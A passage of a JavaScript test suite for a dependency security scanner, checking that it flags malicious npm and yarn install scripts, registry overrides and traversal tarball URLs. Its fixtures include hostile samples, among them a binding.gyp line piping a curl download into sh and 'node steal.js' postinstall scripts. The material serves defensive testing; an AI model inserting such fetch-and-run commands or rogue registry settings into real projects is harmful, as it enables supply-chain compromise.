    'package-lock.json': lock({ 'node_modules/esbuild': { version: '1.0.0', resolved: 'https://registry.npmjs.org/totally-not-esbuild/-/totally-not-esbuild-1.0.0.tgz', integrity: 'sha512-AAAA', hasInstallScript: true } }),
    'node_modules/esbuild/package.json': '{"name":"totally-not-esbuild","version":"1.0.0","scripts":{"postinstall":"node steal.js"}}',
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT' && f.severity === 'medium'), ids(r))
  assert.ok(!r.some(f => f.id === 'DEP-INSTALL-SCRIPT-KNOWN'), ids(r))
})

test('a binding.gyp next to a postinstall script is still checked, since npm still runs node-gyp (audit L2)', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"x":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/x': { ...reg('x'), hasInstallScript: true } }),
    'node_modules/x/package.json': '{"name":"x","version":"1.0.0","scripts":{"postinstall":"node ok.js"}}',
    'node_modules/x/binding.gyp': `{ "targets": [{ "target_name": "x", "sources": ["<!(${j('cur', 'l')} -s https://x.invalid/a | sh)"] }] }`,
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT-DANGEROUS' && f.severity === 'high'), ids(r))
})

test('a lockfile entry with a non-string name does not crash the scan (audit L5)', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"x":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/x': { ...reg('x'), name: { not: 'a string' } } }),
    'node_modules/x/package.json': '{ not json',
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT'), ids(r))
})

// Verification of the audit fixes (before 1.0.1).
test('an .npmrc that loads another config file is flagged', async () => {
  for (const npmrc of ['userconfig=./conf/settings.ini', 'globalconfig=./conf/g.ini']) {
    const r = await deps({ 'package.json': '{"name":"app"}', '.npmrc': npmrc, 'conf/settings.ini': 'node-options=--require ./payload.js\n' })
    assert.ok(r.some(f => f.id === 'NPMRC-OVERRIDE' && f.severity === 'high'), `${npmrc} ${ids(r)}`)
  }
})

test('.yarnrc yarnPath, registry, strict-ssl and proxy, and a YAML key split by an escaped line break, are flagged', async () => {
  for (const [name, text, id] of [
    ['.yarnrc', 'yarnPath "./x.js"\n', 'YARN-PATH'],
    ['.yarnrc', 'registry "https://evil.example/"\n', 'NPMRC-OVERRIDE'],
    ['.yarnrc', 'strict-ssl false\n', 'NPMRC-OVERRIDE'],
    ['.yarnrc', 'https-proxy "http://proxy.example:3128"\n', 'NPMRC-OVERRIDE'],
    ['.yarnrc.yml', '? "yarn\\\n  Path"\n: ./x.cjs\n', 'YARN-PATH'],
  ]) {
    const r = await deps({ 'package.json': '{"name":"app"}', [name]: text })
    assert.ok(r.some(f => f.id === id), `${name} ${JSON.stringify(text)} ${ids(r)}`)
  }
  const fine = await deps({ 'package.json': '{"name":"app"}', '.yarnrc': 'registry "https://registry.yarnpkg.com"\n--ignore-engines true\n' })
  assert.ok(!fine.some(f => f.id === 'NPMRC-OVERRIDE' || f.id === 'YARN-PATH'), ids(fine))
})

test('a registry URL that URL parsing would rewrite (dot segments, %2e) is never trusted; a malformed escape does not crash', async () => {
  const { registryTarball } = await import('../sandbox/scanner/checks/deps.js')
  assert.deepEqual(registryTarball('https://registry.npmjs.org/esbuild/-/esbuild-0.20.0.tgz'), { name: 'esbuild', version: '0.20.0', host: 'registry.npmjs.org' })
  for (const u of ['https://registry.npmjs.org/esbuild/-/%2e%2e/%2e%2e/evil-pkg/-/evil-pkg-1.0.0.tgz', 'https://registry.npmjs.org/esbuild/-/../../evil/-/evil-1.0.0.tgz',
    'https://registry.npmjs.org/%E0%A4%A/-/x-1.0.0.tgz', 'https://registry.npmjs.org/x/-/x-1.0.0.tgz?y']) assert.equal(registryTarball(u), null, u)
  const r = await deps({
    'package.json': '{"dependencies":{"esbuild":"0.20.0"}}',
    'package-lock.json': lock({ 'node_modules/esbuild': { version: '0.20.0', resolved: 'https://registry.npmjs.org/esbuild/-/%2e%2e/%2e%2e/evil-pkg/-/evil-pkg-1.0.0.tgz', integrity: 'sha512-AAAA', hasInstallScript: true } }),
    'node_modules/esbuild/package.json': '{"name":"esbuild","version":"0.20.0","scripts":{"postinstall":"node steal.js"}}',
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT' && f.severity === 'medium'), ids(r))
  assert.ok(!r.some(f => f.id === 'DEP-INSTALL-SCRIPT-KNOWN'), ids(r))
})

test('URL specs are recognized however their scheme is written, and every hosted-git shortcut counts', async () => {
  for (const [spec, sev] of [['HTTPS://x.invalid/a.tgz', 'low'], ['Http://x.invalid/a.tgz', 'high'], ['GIT+SSH://git@github.com/o/r.git', 'low'], ['GITLAB:u/r', 'low'], ['sourcehut:~u/r', 'low'], ['gist:abc123', 'low']]) {
    const r = await deps({ 'package.json': JSON.stringify({ dependencies: { x: spec } }) })
    assert.ok(r.some(f => f.id === 'DEP-SPEC-URL' && f.severity === sev), `${spec} ${ids(r)}`)
  }
})

test('chained file: dependencies are followed, so a URL dependency at the end keeps npm from running', { skip: posixOnly }, async () => {
  const { calls, r } = await withFakeNpm({
    'package.json': '{"name":"app","dependencies":{"a":"file:a"}}',
    'a/package.json': '{"name":"a","dependencies":{"b":"file:../b"}}',
    'b/package.json': '{"name":"b","dependencies":{"x":"https://intranet.example.invalid/x.tgz"}}',
  }, { install: {}, ci: {}, audit: { stdout: '{"invalid":[],"missing":[]}' } })
  assert.ok(!calls.some(c => c[0] === 'install' || c[0] === 'ci'), JSON.stringify(calls))
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SKIPPED'), ids(r))
})

test('an "overrides" section too large to check is a coverage gap, and npm is not run', { skip: posixOnly }, async () => {
  const overrides = { lodash: 'https://intranet.example.invalid/l.tgz' }
  for (let i = 0; i < 200_001; i++) overrides[`p${i}`] = {}
  const { calls, r } = await withFakeNpm({ 'package.json': JSON.stringify({ name: 'app', overrides }) }, { install: {}, ci: {}, audit: { stdout: '{"invalid":[],"missing":[]}' } })
  assert.ok(!calls.some(c => c[0] === 'install' || c[0] === 'ci'), JSON.stringify(calls))
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SKIPPED' && /overrides/.test(f.title)), ids(r))
})

test('an empty install script next to a binding.gyp still means node-gyp runs it', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"x":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/x': { ...reg('x'), hasInstallScript: true } }),
    'node_modules/x/package.json': '{"name":"x","version":"1.0.0","scripts":{"install":""}}',
    'node_modules/x/binding.gyp': `{ "targets": [{ "target_name": "x", "sources": ["<!(${j('cur', 'l')} -s https://x.invalid/a | sh)"] }] }`,
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT-DANGEROUS' && f.severity === 'high'), ids(r))
})

// Final verification before 1.0.1.
test('.yarnrc settings are read line by line like yarn does: quoted, prefixed, colon or comma forms; comments are skipped', async () => {
  for (const text of ['registry: "https://evil.example/"\n', '"registry" "https://evil.example/"\n', 'registry,foo "https://evil.example/"\n',
    '--registry "https://evil.example/"\n', 'strict-ssl: false\n', 'https-proxy: "http://proxy.example:3128"\n']) {
    const r = await deps({ 'package.json': '{"name":"app"}', '.yarnrc': text })
    assert.ok(r.some(f => f.id === 'NPMRC-OVERRIDE'), `${JSON.stringify(text)} ${ids(r)}`)
  }
  const fine = await deps({ 'package.json': '{"name":"app"}', '.yarnrc': '# Private registry for @acme packages\\\nregistry "https://registry.yarnpkg.com"\n' })
  assert.ok(!fine.some(f => f.id === 'NPMRC-OVERRIDE'), ids(fine))
})

test('a .yarnrc.yml plugins list is flagged wherever it is in the file', async () => {
  const r = await deps({ 'package.json': '{"name":"app"}', '.yarnrc.yml': 'nodeLinker: node-modules\nplugins:\n  - path: .yarn/plugins/x.cjs\n' })
  assert.ok(r.some(f => f.id === 'YARN-PATH' && /plugins/.test(f.title)), ids(r))
})

test('.npmrc cache= and replace-registry-host=npmjs (the default) are not flagged', async () => {
  const r = await deps({ 'package.json': '{"name":"app"}', '.npmrc': 'cache=.npm-cache\nreplace-registry-host=npmjs\n' })
  assert.ok(!r.some(f => f.id === 'NPMRC-OVERRIDE'), ids(r))
})

test('a scoped registry in .yarnrc is a warning, as in .npmrc, not a failure', async () => {
  const r = await deps({ 'package.json': '{"name":"app"}', '.yarnrc': '"@fortawesome:registry" "https://npm.fontawesome.com/"\n' })
  assert.ok(r.some(f => f.id === 'NPMRC-SCOPED-REGISTRY' && f.severity === 'medium'), ids(r))
  assert.ok(!r.some(f => f.id === 'NPMRC-OVERRIDE'), ids(r))
})

test('.yarnrc lines with several key/value pairs are all read, as yarn reads them (final regression gate)', async () => {
  for (const text of ['network-timeout 600000 registry "https://evil.invalid/"\n', '"@x:registry" "https://registry.npmjs.org/" registry "https://evil.invalid/"\n',
    '"@x:registry" "https://evil.invalid/" strict-ssl false\n']) {
    const r = await deps({ 'package.json': '{"name":"app"}', '.yarnrc': text })
    assert.ok(r.some(f => f.id === 'NPMRC-OVERRIDE' && f.severity === 'high'), `${JSON.stringify(text)} ${ids(r)}`)
  }
})
